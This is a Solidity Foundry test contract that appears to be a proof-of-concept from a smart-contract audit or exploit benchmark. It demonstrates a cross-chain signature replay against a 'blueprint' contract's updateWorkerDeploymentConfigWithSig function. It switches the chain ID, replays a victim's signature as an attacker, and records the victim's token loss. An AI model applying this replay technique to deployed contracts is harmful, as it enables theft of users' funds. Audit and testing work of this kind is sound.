// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_391_L04_r2 is ExhibitHarness {
    function exploit() internal override {
        address user = vm.addr(0xA11CE);
        address attacker = address(0xBEEF);
        _setup(user, 100e18);
        (bytes32 requestID, string memory updatedConfig, bytes memory sig) = _createAndSign(user);
        uint256 balBefore = mockToken.balanceOf(user);
        bool ok = _replay(attacker, requestID, updatedConfig, sig);
        assertTrue(ok, "cross-chain replay failed");
        _impact("victim_loss", balBefore - mockToken.balanceOf(user));
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);
    }

    function _setup(address user, uint256 cost) internal {
        mockToken.mint(user, 1000e18);
        vm.prank(user);
        mockToken.approve(address(blueprint), type(uint256).max);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), cost);
    }

    function _createAndSign(address user)
        internal
        returns (bytes32 requestID, string memory updatedConfig, bytes memory sig)
    {
        vm.prank(user);
        requestID = blueprint.createAgentWithToken(
            projectId, "proposal", address(0), "server", address(mockToken)
        );
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(projectId, requestID);

        updatedConfig = "updated";
        bytes32 digest = blueprint.getRequestDeploymentDigest(
            projectId, updatedConfig, "app.crestal.network"
        );
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        sig = abi.encodePacked(r, s, v);

        vm.prank(user);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID, updatedConfig, sig
        );
    }

    function _replay(address attacker, bytes32 requestID, string memory updatedConfig, bytes memory sig)
        internal
        returns (bool ok)
    {
        vm.chainId(8453);
        vm.prank(attacker);
        (ok,) = address(blueprint).call(
            abi.encodeWithSignature(
                "updateWorkerDeploymentConfigWithSig(address,bytes32,bytes32,string,bytes)",
                address(mockToken), projectId, requestID, updatedConfig, sig
            )
        );
    }
}
